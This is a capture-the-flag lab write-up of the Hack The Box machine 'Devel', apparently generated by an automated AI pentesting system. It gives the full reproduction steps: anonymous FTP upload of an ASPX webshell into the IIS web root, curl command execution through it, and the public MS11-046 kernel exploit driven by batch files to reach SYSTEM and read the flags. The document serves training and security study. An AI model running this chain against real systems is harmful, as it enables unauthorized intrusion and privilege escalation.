# Devel (HTB machine 3)

- **Difficulty** 34 (Easy), Windows
- **Started** 2026-11-26T13:42:49Z, IP `10.129.137.168`
- **ArTeX task** 40
- **User flag** `1f316a878b7cb320dfce9b9ebe6c58e6` — accepted
- **Root flag** `1dc7482a0c84138ba6e44e63df395ea9` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 125 blobs referencing `10.129.137.168`.
- ArTeX task `40`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — Anonymous FTP write access to IIS web root enables unauthenticated ASPX webshell RCE (HTB Devel) (finding #77, `remote-code-execution`)
  - **high** — Unpatched Windows 7 RTM (6.1.7600 x86) local privilege escalation via MS11-046 / CVE-2011-1249 (afd.sys) — iis apppool\web to SYSTEM (finding #78, `local-privilege-escalation`)

## Evidence-backed expansion

### Enumeration

- Asset: Service (finding #77)
- 10.129.137.168:21: Microsoft ftpd (finding #77)
- 10.129.137.168:80: Microsoft IIS httpd 7.5 (finding #77)
- C:\inetpub\wwwroot: filesystem (finding #77)
- Host: Windows 7 Enterprise, build 6.1.7600, 32-bit (finding #77)
- Host: devel / 10.129.137.168, Windows 7 Enterprise, build 6.1.7600 (RTM), x86 (32-bit). (finding #78)
- Kernel component: afd.sys (Ancillary Function Driver for WinSock), missing the MS11-046 fix; kernel base ntkrnlpa.exe at 0x82847000, HalDispatchTable offset 0x009f93b8 in the observed run (offsets varied slightly per run, e.g. 0x008d0000 / 0x009f93b8). (finding #78)
- Attacker context needed: any local code execution on the host as a low-privileged user. In this chain: the IIS application-pool identity iis apppool\web (IIS APPPOOL\web), reached through the ASPX webshell dropped via anonymous FTP write to C:\inetpub\wwwroot. (finding #78)
- Related, distinct finding: #77 — anonymous FTP write access to C:\inetpub\wwwroot (remote code execution). That is the delivery vector, not the same defect; this report covers only the kernel LPE. (finding #78)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #77 (critical, `remote-code-execution`) — Anonymous FTP write access to IIS web root enables unauthenticated ASPX webshell RCE (HTB Devel)**
- **Enumeration / affected scope:** (1) Asset: Service (2) 10.129.137.168:21: Microsoft ftpd (3) 10.129.137.168:80: Microsoft IIS httpd 7.5 (4) C:\inetpub\wwwroot: filesystem (5) Host: Windows 7 Enterprise, build 6.1.7600, 32-bit
- **Attack path:** The Microsoft FTP service on 10.129.137.168 ("Devel") accepts anonymous logins and grants them write access to the IIS 7.5 document root C:\inetpub\wwwroot. Because that same directory is what IIS serves, an unauthenticated attacker can upload an .aspx page and have it executed by the web server, giving arbitrary command execution as iis apppool\web.
- **Key reproduction steps:** (1) Confirm exposure: nmap -Pn -sV -p 21,80 10.129.137.168 → 21/tcp open ftp Microsoft ftpd, 80/tcp open http Microsoft IIS httpd 7.5. (2) Log in anonymously and verify the listing is the IIS web root (iisstart.htm, welcome.png): from ftplib import FTP ftp = FTP(); ftp.connect('10.129.137.168', 21, timeout=15) print(ftp.getwelcome()) # 220 Microsoft FTP Service print(ftp.login('anonymous','anonymous@test')) # 230 User logged in. print(ftp.pwd()) # / ftp.retrlines('LIST', print) # iisstart.htm, welcome.png -> C:\inetpub\wwwroot (3) Prove write access: ftp.storbinary('STOR testwrite.txt', io.BytesIO(b'hello')) # succeeds (4) Upload an ASPX webshell (shell.aspx, 500 bytes) via the same anonymous session: ftp.storbinary('STOR shell.aspx', open('shell.aspx','rb')) (5) Execute commands through the web server: curl -s --noproxy '*' 'http://10.129.137.168/shell.aspx?cmd=whoami' curl -s --noproxy '*' 'http://10.129.137.168/shell.aspx?cmd=hostname%26%26ver' (URL-encode & as %26; ASP.NET request validation rejects raw <> in the query string, so redirect output through batch files when needed.)
- **Outcome / measured impact:** 2 of 2 command-execution payloads returned the target's own output (whoami and hostname && ver), i.e. 100% of webshell requests exercised produced executed output, not an error page. 6 files were written into C:\inetpub\wwwroot by unauthenticated FTP during the run (shell.aspx, testwrite.txt [deleted after test], cmds.bat, run.bat, ms11-046.exe, ms15-051.exe), confirmed by a final directory listing — i.e. the write primitive is not limited to one filename or one extension. The webshell was reused across 10 distinct HTTP requests (work steps 18964–19026) and stayed functional; it served as the sole foothold for the escalation chain. Reach went beyond the web context: the same foothold ran a kernel exploit and executed commands as nt authority\system, which copied both flags into the web root and they were fetched back (1f316a..., 1dc74...). This is a measured end-to-end compromise, not a theoretical path. Proof basis: executed live against 10.129.137.168. Note that the automated traffic-binding mechanism was off for this finding (traffic_count: 0); the evidence below is the original recorded tool output from work #1 (intent 532, steps 18908 / 18957 / 18961 / 19037), reproduced verbatim.

**Finding #78 (high, `local-privilege-escalation`) — Unpatched Windows 7 RTM (6.1.7600 x86) local privilege escalation via MS11-046 / CVE-2011-1249 (afd.sys) — iis apppool\web to SYSTEM**
- **Enumeration / affected scope:** (1) Host: devel / 10.129.137.168, Windows 7 Enterprise, build 6.1.7600 (RTM), x86 (32-bit). (2) Kernel component: afd.sys (Ancillary Function Driver for WinSock), missing the MS11-046 fix; kernel base ntkrnlpa.exe at 0x82847000, HalDispatchTable offset 0x009f93b8 in the observed run (offsets varied slightly per run, e.g. 0x008d0000 / 0x009f93b8). (3) Attacker context needed: any local code execution on the host as a low-privileged user. In this chain: the IIS application-pool identity iis apppool\web (IIS APPPOOL\web), reached through the ASPX webshell dropped via anonymous FTP write to C:\inetpub\wwwroot. (4) Related, distinct finding: #77 — anonymous FTP write access to C:\inetpub\wwwroot (remote code execution). That is the delivery vector, not the same defect; this report covers only the kernel LPE.
- **Attack path:** The target host devel (10.129.137.168) runs unpatched Windows 7 Enterprise RTM, Microsoft Windows [Version 6.1.7600] x86, and the public MS11-046 (CVE-2011-1249, afd.sys) local kernel exploit ran successfully from the IIS worker process, elevating iis apppool\web to NT AUTHORITY\SYSTEM. That token change made both protected flag files readable and readable over HTTP.
- **Key reproduction steps:** (1) Obtain code execution as the IIS identity (per finding #77: anonymous FTP STOR shell.aspx into the web root, then GET /shell.aspx?cmd=...). whoami → iis apppool\web; ver → Microsoft Windows [Version 6.1.7600]. (2) Confirm the containment boundary: type "C:\Users\babis\Desktop\user.txt" and type "C:\Users\Administrator\Desktop\root.txt" → both Access is denied. (3) Fetch the MS11-046 x86 exploit (ms11-046.exe, by Tomislav Paskalev, CVE-2011-1249) from https://github.com/SecWiki/windows-kernel-exploits/tree/master/MS11-046 and upload it by anonymous FTP to C:\inetpub\wwwroot (112,815 bytes). (4) The exploit spawns an interactive SYSTEM cmd.exe reading stdin. Because the webshell provides no TTY (and EOF stdin makes the SYSTEM shell exit immediately), drive it from files. Create cmds.bat: copy /y "C:\Users\babis\Desktop\user.txt" C:\inetpub\wwwroot\u.txt copy /y "C:\Users\Administrator\Desktop\root.txt" C:\inetpub\wwwroot\r.txt type "C:\Users\babis\Desktop\user.txt" type "C:\Users\Administrator\Desktop\root.txt" Create run.bat: @echo off C:\inetpub\wwwroot\ms11-046.exe < C:\inetpub\wwwroot\cmds.bat (5) Upload both batch files by anonymous FTP, then execute: curl -s --noproxy '*' 'http://10.129.137.168/shell.aspx?cmd=cmd+/c+C:%5Cinetpub%5Cwwwroot%5Crun.bat' (Putting < in the query string directly trips ASP.NET request validation — hence the wrapper batch file.) (6) Read the copied flags: curl -s --noproxy '*' http://10.129.137.168/u.txt # <hex omitted> curl -s --noproxy '*' http://10.129.137.168/r.txt # <hex omitted>
- **Outcome / measured impact:** Identity change: 1 of 1 exploit binary (MS11-046 x86) produced a SYSTEM token. Pre-escalation whoami returned iis apppool\web; post-exploit whoami returned nt authority\system. Reproduction runs: 3 of 3 ms11-046 executions reached [+] Done / [*] Spawning shell (direct run, output-redirected run, and stdin-redirected run.bat run). File access: 2 of 2 protected flag files were read. Before escalation, 2 of 2 reads failed with Access is denied. (type on both files; icacls C:\Users\babis and C:\Users\Administrator both returned Access is denied.). After escalation, 2 of 2 copies succeeded (1 file(s) copied. twice) and 2 of 2 type outputs returned the flag strings. Objectives: 2 of 2 (user.txt = <hex omitted>, root.txt = <hex omitted>). Counterevidence recorded: MS15-051 (37049-32.exe) was tried first and produced no output and no file when launched from the session-0 IIS process (0 of 1 binary effective), so MS11-046 was used. Proof basis: executed live against 10.129.137.168.

### Privilege escalation

- **Finding #77 (critical) — Anonymous FTP write access to IIS web root enables unauthenticated ASPX webshell RCE (HTB Devel):** The Microsoft FTP service on 10.129.137.168 ("Devel") accepts anonymous logins and grants them write access to the IIS 7.5 document root C:\inetpub\wwwroot. Because that same directory is what IIS serves, an unauthenticated attacker can upload an .aspx page and have it executed by the web server, giving arbitrary command execution as iis apppool\web.
- **Finding #78 (high) — Unpatched Windows 7 RTM (6.1.7600 x86) local privilege escalation via MS11-046 / CVE-2011-1249 (afd.sys) — iis apppool\web to SYSTEM:** The target host devel (10.129.137.168) runs unpatched Windows 7 Enterprise RTM, Microsoft Windows [Version 6.1.7600] x86, and the public MS11-046 (CVE-2011-1249, afd.sys) local kernel exploit ran successfully from the IIS worker process, elevating iis apppool\web to NT AUTHORITY\SYSTEM. That token change made both protected flag files readable and readable over HTTP.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 3).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=40` has status `done`, completed `2026-11-26T13:55:34.348852+00:00`.
- Findings recorded for this task: 2 (finding IDs #77, #78).

### Source references

- Queue entry: `notes/queue.json` (id 3, slug `devel-3`, state `solved`, retired `true`).
- Task record: `data/tasks/40/` (15 files; task name `HTB Devel (10.129.137.168)`).
- Local ARTEX task DB findings: #77, #78.
- Captured transcripts: `data/transcripts/conv-78.jsonl`, `data/transcripts/conv-79.jsonl`, `data/transcripts/exp40-planner.jsonl`, `data/transcripts/exp40-worker-i532.jsonl`, `data/transcripts/exp40-worker-i539.jsonl`, `data/transcripts/exp40-worker-i541.jsonl`, `data/transcripts/exp40-worker-i543.jsonl`, `data/transcripts/exp40-worker-i546.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 125 blobs referencing `10.129.137.168`.
- Historical ARTEX run log: `.work/logs/box-3.log` (main checkout).
